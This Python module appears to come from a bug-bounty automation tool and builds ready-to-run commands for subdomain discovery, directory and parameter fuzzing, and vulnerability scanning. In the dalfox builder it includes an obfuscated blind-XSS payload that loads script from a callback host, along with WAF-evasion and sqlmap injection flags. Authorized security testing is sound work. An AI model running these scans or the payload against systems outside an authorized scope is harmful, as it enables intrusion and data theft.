"""Command templates — the methodology, encoded.

Each builder returns a shell-ready command string using the exact flags
from the source methodology (sublist3r/subfinder/httpx/waymore/dirsearch/
arjun/dalfox/ffuf/kiterunner/wafw00f/sqlmap patterns). Tools are only
invoked when ToolRunner.has() confirms they exist.
"""
from __future__ import annotations

import os
import shlex

UA_CHROME = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
             "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

EXTENSIONS = (
    "conf,config,bak,backup,smp,old,db,sql,asp,aspx,py,rb,php,bhp,cache,"
    "cgi,csv,html,inc,jar,js,json,jsp,lock,log,rar,sql.gz,sql.zip,tar,"
    "tar.bz2,txt,wadl,zip,xml,swp,env,ini")


def q(value) -> str:
    return shlex.quote(str(value))


# Program-required headers (RoE compliance), set by build_context from
# config.http.extra_headers — e.g. Intigriti's mandatory
# X-Bug-Bounty identification header, which must ride every request.
EXTRA_HEADERS: list = []      # [(name, value), ...]


def _hdr_flags() -> str:
    """-H flags for tools that support custom headers (ffuf)."""
    return " ".join(f'-H {q(f"{n}: {v}")}' for n, v in EXTRA_HEADERS)


# --------------------------------------------------------------------------
# Recon
# --------------------------------------------------------------------------

def cmd_sublist3r(domain, out_file):
    return (f"sublist3r -d {q(domain)} -b -t 50 -v -o {q(out_file)}")


def cmd_subfinder(domain, out_file):
    return (f"subfinder -d {q(domain)} -silent -all -o {q(out_file)}")


def cmd_httpx_filter(subs_file, out_file):
    return (f"httpx -l {q(subs_file)} -silent -random-agent "
            f"-mc 200,204,301,302,403 -t 30 -o {q(out_file)}")


def cmd_waymore(subs_file, out_file):
    return (f"waymore -i {q(subs_file)} -mode B "
            f"-oU {q(out_file)} -p 5 -mc 200")


def cmd_gau(domain, out_file):
    return (f"gau {q(domain)} --threads 5 > {q(out_file)}")


def cmd_gospider(seed_url, out_file):
    return (f"gospider -s {q(seed_url)} -a -w --sitemap -r -c 20 -d 2 "
            f"| tee {q(out_file)}")


def cmd_katana_js(live_file, out_file):
    return (f"katana -u {q(live_file)} -silent -d 3 "
            f"| grep -E '\\.js($|\\?)' | tee {q(out_file)}")


def cmd_mantra_js(js_file):
    return f"cat {q(js_file)} | mantra"


# Subdomain fuzzing patterns from the methodology writeups:
#   adminFUZZ.target.com / FUZZ-admin.target.com / admin-FUZZ.target.com ...
def cmd_ffuf_subdomain_fuzz(domain, wordlist, out_file, threads=100):
    base = domain.lstrip("www.")
    patterns = [
        f"https://adminFUZZ.{q(base)}", f"https://FUZZ-admin.{q(base)}",
        f"https://admin-FUZZ.{q(base)}", f"https://FUZZadmin.{q(base)}",
        f"https://admin.FUZZ.{q(base)}",
    ]
    joined = " ".join(patterns)
    return (f"ffuf -w {q(wordlist)} -u '{joined}' -c -t {threads} "
            f"-mc all -fs 0 -of csv -o {q(out_file)} {_hdr_flags()}")


def cmd_ffuf_vhost(ip, domain, wordlist, out_file):
    return (f"ffuf -w {q(wordlist)} -u https://{q(ip)}/ "
            f"-H 'host: FUZZ.{q(domain)}' -fc 403 -c "
            f"-of csv -o {q(out_file)} {_hdr_flags()}")


# --------------------------------------------------------------------------
# Discovery
# --------------------------------------------------------------------------

def cmd_dirsearch(url, proxy, out_file, wordlist):
    return (f"dirsearch -u {q(url)} -e '{EXTENSIONS}' --full-url "
            f"--delay=10 --timeout=30 -p {q(proxy or '127.0.0.1:8080')} "
            f"--random-agent -t 50 -w {q(wordlist)} -o {q(out_file)}")


def cmd_ffuf_dirs(base_url, wordlist, out_file, threads=40):
    return (f"ffuf -w {q(wordlist)} -u {q(base_url)}/FUZZ -ac "
            f"-t {threads} -of csv -o {q(out_file)} {_hdr_flags()}")


def cmd_ffuf_params(url, wordlist, out_file, threads=40):
    return (f"ffuf -w {q(wordlist)} -u {q(url)}?FUZZ=test -ac "
            f"-t {threads} -of csv -o {q(out_file)} {_hdr_flags()}")


def cmd_arjun(url, out_file, proxy=None):
    proxy_part = f" -oB {q(proxy)}" if proxy else ""
    return (f"arjun -u {q(url)} -t 10 -c 300 -T 30 -d 10{proxy_part} "
            f"-m GET,POST -oT {q(out_file)}")


def cmd_arjun_bulk(file, out_file, proxy=None):
    proxy_part = f" -oB {q(proxy)}" if proxy else ""
    return (f"arjun -i {q(file)} -t 10 -c 300 -T 30 -d 10{proxy_part} "
            f"-m GET,POST -oT {q(out_file)}")


def cmd_kiterunner(base_url, wordlist):
    return (f"kiterunner -w {q(wordlist)} -u {q(base_url)} "
            f"-t 50 -j 50 -D 5 -x 5")


def cmd_linkfinder(url):
    return f"python3 linkfinder.py -i {q(url)} -o cli"


# --------------------------------------------------------------------------
# Vulnerability scanning
# --------------------------------------------------------------------------

def cmd_dalfox_file(file, out_file, proxy=None, blind_host=None):
    """Dalfox with WAF evasion + blind XSS callback (methodology flags)."""
    parts = [
        "dalfox", "file", q(file),
        "--waf-evasion",
        f"--user-agent {q(UA_CHROME)}",
        "--timeout", "30",
        "--deep-domxss",
        "-o", q(out_file),
    ]
    if proxy:
        parts.append(f"--proxy {q(proxy)}")
    if blind_host:
        payload = ('"><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCg'
                   'ic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8v' + blind_host +
                   'L2M7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChhKTs='
                   ' onerror=eval(atob(this.id))>')
        parts.append(f"-b {q(payload)}")
    return " ".join(parts)


def cmd_wafw00f(url):
    return f"wafw00f {q(url)} -a"


def cmd_sqlmap_timebased(url, out_file):
    return (f"sqlmap -u {q(url)} --batch --level=3 --risk=2 "
            f"--technique=BT --threads=1 --random-agent "
            f"--output-dir={q(os.path.dirname(out_file) or '.')}")


# --------------------------------------------------------------------------
# Burp-centric workflows (methodology section 1)
# --------------------------------------------------------------------------

def cmd_passurls(urls_file, proxy="127.0.0.1:8080"):
    """Feed every collected URL into Burp's sitemap via proxy."""
    return f"passurls -p {q(proxy)} -l {q(urls_file)}"


def cmd_crawley(seed_url, out_file, proxy="127.0.0.1:8080"):
    """Deep headless crawl through the Burp proxy (methodology's
    'crazy results' technique — high CPU/RAM)."""
    return (f"crawley -headless -delay 10ms -depth -1 -subdomains -all "
            f"-timeout 30s "
            f"-user-agent {q(UA_CHROME)} -dirs show {q(seed_url)} "
            f"| tee {q(out_file)}")


def cmd_iis_shortname(url):
    return f"iis_shortname_scanner.py {q(url)}"


def cmd_subdomain_takeover_scan(subs_file):
    return (f"subjack -w {q(subs_file)} -t 50 -timeout 30 "
            f"-ssl -v")


# --------------------------------------------------------------------------
# Helpers
# --------------------------------------------------------------------------

def wordlist(config: dict, key: str, fallback: str) -> str:
    path = os.path.expanduser(str(config.get(key) or fallback))
    return path if path else fallback


COMMANDS = {
    "sublist3r": cmd_sublist3r, "subfinder": cmd_subfinder,
    "httpx": cmd_httpx_filter, "waymore": cmd_waymore, "gau": cmd_gau,
    "gospider": cmd_gospider, "katana_js": cmd_katana_js,
    "mantra_js": cmd_mantra_js,
    "ffuf_subdomain_fuzz": cmd_ffuf_subdomain_fuzz,
    "ffuf_vhost": cmd_ffuf_vhost,
    "dirsearch": cmd_dirsearch, "ffuf_dirs": cmd_ffuf_dirs,
    "ffuf_params": cmd_ffuf_params,
    "arjun": cmd_arjun, "arjun_bulk": cmd_arjun_bulk,
    "kiterunner": cmd_kiterunner, "linkfinder": cmd_linkfinder,
    "dalfox_file": cmd_dalfox_file, "wafw00f": cmd_wafw00f,
    "sqlmap_timebased": cmd_sqlmap_timebased,
    "passurls": cmd_passurls, "crawley": cmd_crawley,
    "iis_shortname": cmd_iis_shortname,
    "subjack": cmd_subdomain_takeover_scan,
}
